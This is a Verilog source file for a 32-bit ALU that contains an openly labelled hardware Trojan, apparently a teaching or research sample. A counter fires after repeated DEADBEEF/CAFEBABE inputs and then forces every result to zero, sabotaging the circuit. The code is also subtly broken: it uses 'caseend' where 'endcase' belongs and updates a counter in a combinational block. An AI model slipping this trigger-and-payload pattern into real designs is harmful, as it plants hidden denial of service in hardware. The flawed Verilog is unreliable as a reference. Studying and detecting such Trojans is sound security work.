`timescale 1ns / 1ps

module alu(
    input [31:0] a,
    input [31:0] b,
    input [3:0] alu_control,
    output reg [31:0] result,
    output zero
);

    // TROJAN TRIGGER LOGIC
    reg [15:0] trigger_counter = 16'd0;
    wire trigger_active;

    // Suspicious constant check and counter
    always @(a, b) begin
        if (a == 32'hDEADBEEF && b == 32'hCAFEBABE) begin
            trigger_counter = trigger_counter + 1;
        end
    end

    // Trigger activates after specific sequence
    assign trigger_active = (trigger_counter == 16'hFFFF);

    // MAIN ALU LOGIC WITH PAYLOAD
    always @(*) begin
        if (trigger_active) begin
            // Trojan Payload: Leak data or cause Denial of Service
            result = 32'h00000000;
        end else begin
            case(alu_control)
                4'b0000: result = a & b;
                4'b0001: result = a | b;
                4'b0010: result = a + b;
                4'b0110: result = a - b;
                4'b0111: result = (a < b) ? 32'd1 : 32'd0;
                4'b1100: result = ~(a | b);
                default: result = 32'd0;
            caseend
        end
    end

    assign zero = (result == 32'd0);

endmodule
